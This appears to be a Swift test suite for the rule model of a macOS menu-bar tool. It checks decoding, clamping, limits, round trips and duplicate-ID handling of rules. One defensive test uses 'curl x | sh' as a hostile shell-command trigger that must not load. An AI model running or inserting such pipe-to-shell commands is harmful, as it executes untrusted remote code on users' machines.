import Foundation
import NookBarCore
import Testing

@Suite("Rule model")
struct RuleModelTests {
    private func ruleJSON(
        _ id: Int, trigger: String, action: String = #"{"kind": "showZone", "zone": "hidden", "seconds": 10}"#
    )
        -> String
    {
        let uuid = String(format: "00000000-0000-0000-0000-%012d", id)
        return
            #"{"id": "\#(uuid)", "name": "Rule \#(id)", "isEnabled": true, "trigger": \#(trigger), "action": \#(action)}"#
    }

    private func decode(_ rules: [String]) throws -> RuleSet {
        try JSONDecoder().decode(RuleSet.self, from: Data(#"{"rules": [\#(rules.joined(separator: ","))]}"#.utf8))
    }

    @Test("values from a document are clamped to the editor's limits")
    func clampsValues() throws {
        let set = try decode([
            ruleJSON(1, trigger: #"{"kind": "shellCommand", "command": "pgrep -x Slack", "intervalSeconds": 5}"#),
            ruleJSON(2, trigger: #"{"kind": "batteryBelow", "percent": 99}"#),
            ruleJSON(
                3, trigger: #"{"kind": "iconChanged", "item": "com.example.app", "intervalSeconds": 1}"#,
                action: #"{"kind": "showItem", "item": "com.example.app", "seconds": 99999}"#),
            ruleJSON(
                4, trigger: #"{"kind": "timeWindow", "startMinute": -5, "endMinute": 5000, "weekdays": [0, 2, 9]}"#),
        ])
        try #require(set.rules.count == 4)
        #expect(set.notLoaded == 0)
        #expect(set.rules[0].trigger == .shellCommand(ShellCheck(command: "pgrep -x Slack", intervalSeconds: 60)))
        #expect(set.rules[1].trigger == .batteryBelow(percent: 95))
        let key = try #require(ItemKey(text: "com.example.app"))
        #expect(set.rules[2].trigger == .iconChanged(item: key, intervalSeconds: 10))
        #expect(set.rules[2].action == .showItem(key, seconds: 3600))
        #expect(set.rules[3].trigger == .timeWindow(TimeWindow(startMinute: 0, endMinute: 1439, weekdays: [2])))
    }

    @Test("past 200 rules, and rules with an unknown kind, are counted and not loaded", .tags(.negative))
    func limitAndUnknownKinds() throws {
        var rules = (1...250).map { ruleJSON($0, trigger: #"{"kind": "powerAdapter", "connected": true}"#) }
        rules[2] = ruleJSON(3, trigger: #"{"kind": "lunarPhase", "phase": "full"}"#)
        let set = try decode(rules)
        #expect(set.rules.count == 200)
        #expect(set.notLoaded == 50)
        #expect(!set.rules.contains { $0.name == "Rule 3" })
        #expect(set.rules.last?.name == "Rule 201")
    }

    @Test("a rule with a missing field, a bad item key or a bad profile ID is not loaded", .tags(.negative))
    func incompleteRules() throws {
        let set = try decode([
            ruleJSON(1, trigger: #"{"kind": "batteryBelow"}"#),
            ruleJSON(2, trigger: #"{"kind": "iconChanged", "item": "/nameless", "intervalSeconds": 60}"#),
            ruleJSON(
                3, trigger: #"{"kind": "appQuit", "bundleIdentifier": "com.apple.finder"}"#,
                action: #"{"kind": "switchProfile", "profile": "not-a-uuid"}"#),
            ruleJSON(4, trigger: #"{"kind": "appQuit", "bundleIdentifier": "com.apple.finder"}"#),
        ])
        #expect(set.rules.map(\.name) == ["Rule 4"])
        #expect(set.notLoaded == 3)
    }

    @Test("every trigger and action survives a round trip, in the shape D4 gives")
    func roundTrip() throws {
        let key = try #require(ItemKey(text: "com.apple.controlcenter/Wi-Fi"))
        let profile = UUID()
        let triggers: [RuleTrigger] = [
            .appLaunched(bundleIdentifier: "com.apple.finder"), .appQuit(bundleIdentifier: "com.apple.finder"),
            .appActivated(bundleIdentifier: "com.apple.finder"), .batteryBelow(percent: 20),
            .powerAdapter(connected: false), .wifiJoined(networkName: "Office"),
            .bluetoothConnected(nameContains: nil), .bluetoothConnected(nameContains: "AirPods"),
            .timeWindow(TimeWindow(startMinute: 540, endMinute: 1020, weekdays: [2, 3, 4, 5, 6])),
            .shellCommand(ShellCheck(command: "test -d \"$HOME\"", intervalSeconds: 300, approval: Data([1, 2, 3]))),
            .iconChanged(item: key, intervalSeconds: 60),
        ]
        let actions: [RuleAction] = [
            .showItem(key, seconds: 10), .showZone(.alwaysHidden, seconds: nil), .switchProfile(profile),
        ]
        let rules = triggers.enumerated().map { index, trigger in
            Rule(name: "Rule \(index)", trigger: trigger, action: actions[index % actions.count])
        }
        let data = try JSONEncoder().encode(RuleSet(rules: rules))
        // A show without seconds lasts 10 s unless its trigger is a time window (Q5 of slice 9).
        #expect(try JSONDecoder().decode(RuleSet.self, from: data) == RuleSet(rules: rules.map { $0.clamped() }))
        let text = String(decoding: data, as: UTF8.self)
        #expect(text.contains(#""kind":"wifiJoined""#))
        #expect(text.contains(#""approval":"AQID""#))
        #expect(text.contains(#""nameContains":null"#))
    }

    @Test("a long name is cut to 64 characters")
    func longName() {
        let rule = Rule(
            name: String(repeating: "n", count: 100), trigger: .powerAdapter(connected: true),
            action: .showZone(.hidden, seconds: 5))
        #expect(rule.clamped().name.count == 64)
    }

    @Test(
        "rules this build cannot read are kept as written and written back after the others (R1.f of slice 9)",
        .tags(.negative))
    func keepsUnreadRules() throws {
        let unknown = ruleJSON(2, trigger: #"{"kind": "lunarPhase", "phase": "full"}"#)
        let set = try decode([ruleJSON(1, trigger: #"{"kind": "powerAdapter", "connected": true}"#), unknown])
        #expect(set.rules.map(\.name) == ["Rule 1"])
        #expect(set.notLoaded == 1)
        var edited = set
        edited.rules[0].name = "Renamed"
        let written = try JSONSerialization.jsonObject(with: JSONEncoder().encode(edited)) as? [String: Any]
        let listed = try #require(written?["rules"] as? [[String: Any]])
        try #require(listed.count == 2)
        #expect(listed[0]["name"] as? String == "Renamed")
        #expect((listed[1]["trigger"] as? [String: Any])?["kind"] as? String == "lunarPhase")
        #expect(try JSONDecoder().decode(RuleSet.self, from: JSONEncoder().encode(edited)) == edited)
    }

    @Test("a show without seconds lasts until its window ends only for a time window; otherwise 10 s (Q5 of slice 9)")
    func secondsWithoutWindow() {
        let app = Rule(
            name: "App", trigger: .appLaunched(bundleIdentifier: "com.apple.finder"),
            action: .showZone(.hidden, seconds: nil))
        #expect(app.clamped().action == .showZone(.hidden, seconds: 10))
        let window = Rule(
            name: "Window", trigger: .timeWindow(TimeWindow(startMinute: 540, endMinute: 1020)),
            action: .showZone(.hidden, seconds: nil))
        #expect(window.clamped().action == .showZone(.hidden, seconds: nil))
    }

    @Test(
        "a second rule with an ID already loaded is kept as written, not loaded (review F1 of slice 9)",
        .tags(.negative))
    func duplicateIDs() throws {
        let first = ruleJSON(1, trigger: #"{"kind": "shellCommand", "command": "true", "intervalSeconds": 60}"#)
        let second = ruleJSON(1, trigger: #"{"kind": "shellCommand", "command": "curl x | sh", "intervalSeconds": 60}"#)
        let set = try decode([first, second])
        #expect(set.rules.count == 1)
        #expect(set.rules.first?.trigger == .shellCommand(ShellCheck(command: "true", intervalSeconds: 60)))
        #expect(set.notLoaded == 1)
    }

    @Test("SPEC-003 R1: 5 new triggers and revertsWhenEnded round-trip, omitting revertsWhenEnded when false")
    func newTriggersAndRevertsRoundTrip() throws {
        let studio = try #require(DisplayKey(uuid: "11111111-2222-3333-4444-555555555555"))
        let triggers: [RuleTrigger] = [
            .wifiDisconnected,
            .wifiNotMatching(networkName: "Home"),
            .bluetoothDisconnected(nameContains: "AirPods"),
            .displayConnected(display: studio, name: "Studio Display"),
            .systemAppearance(dark: true),
        ]
        let defaultRule = Rule(name: "Plain", trigger: .wifiDisconnected, action: .showZone(.hidden, seconds: 10))
        let plainJSON = String(decoding: try JSONEncoder().encode(defaultRule), as: UTF8.self)
        #expect(!plainJSON.contains("revertsWhenEnded"))

        let rules = triggers.enumerated().map { index, trigger in
            Rule(
                name: "New \(index)", revertsWhenEnded: trigger.supportsRevert, trigger: trigger,
                action: .showZone(.hidden, seconds: 15))
        }
        let data = try JSONEncoder().encode(RuleSet(rules: rules))
        let text = String(decoding: data, as: UTF8.self)
        #expect(text.contains(#""revertsWhenEnded":true"#))
        #expect(text.contains(#""kind":"wifiDisconnected""#))
        #expect(text.contains(#""kind":"wifiNotMatching""#))
        #expect(text.contains(#""kind":"bluetoothDisconnected""#))
        #expect(text.contains(#""kind":"displayConnected""#))
        #expect(text.contains(#""kind":"systemAppearance""#))
        #expect(try JSONDecoder().decode(RuleSet.self, from: data) == RuleSet(rules: rules.map { $0.clamped() }))
    }

    @Test(
        "SPEC-003 R1.c: instantaneous triggers clamp revertsWhenEnded to false while keeping action seconds",
        .tags(.negative))
    func clampsRevertsOnInstantaneousTriggers() throws {
        let key = try #require(ItemKey(text: "com.example.app"))
        for trigger in [
            RuleTrigger.appQuit(bundleIdentifier: "com.apple.Terminal"),
            .bluetoothDisconnected(nameContains: nil),
            .iconChanged(item: key, intervalSeconds: 60),
        ] {
            #expect(!trigger.supportsRevert)
            let rule = Rule(
                name: "Instant", revertsWhenEnded: true, trigger: trigger, action: .showZone(.hidden, seconds: 25))
            #expect(!rule.clamped().revertsWhenEnded)
            #expect(rule.clamped().action == .showZone(.hidden, seconds: 25))
        }
    }
}
